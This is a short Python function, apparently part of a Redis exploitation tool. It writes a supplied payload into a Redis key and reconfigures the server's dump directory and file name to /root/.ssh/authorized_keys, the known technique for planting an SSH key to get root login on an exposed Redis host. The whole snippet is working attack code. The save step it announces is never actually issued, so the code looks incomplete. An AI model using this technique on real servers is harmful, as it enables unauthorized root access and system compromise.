def install(r, payload):
    r.cmd("SET", "sshkey", payload)
    print(r.cmd("CONFIG", "SET", "dir", "/root/.ssh/"))
    print(r.cmd("CONFIG", "SET", "dbfilename", "authorized_keys"))
    print("[*] Saving to disk...")
    print("snapshot disabled")

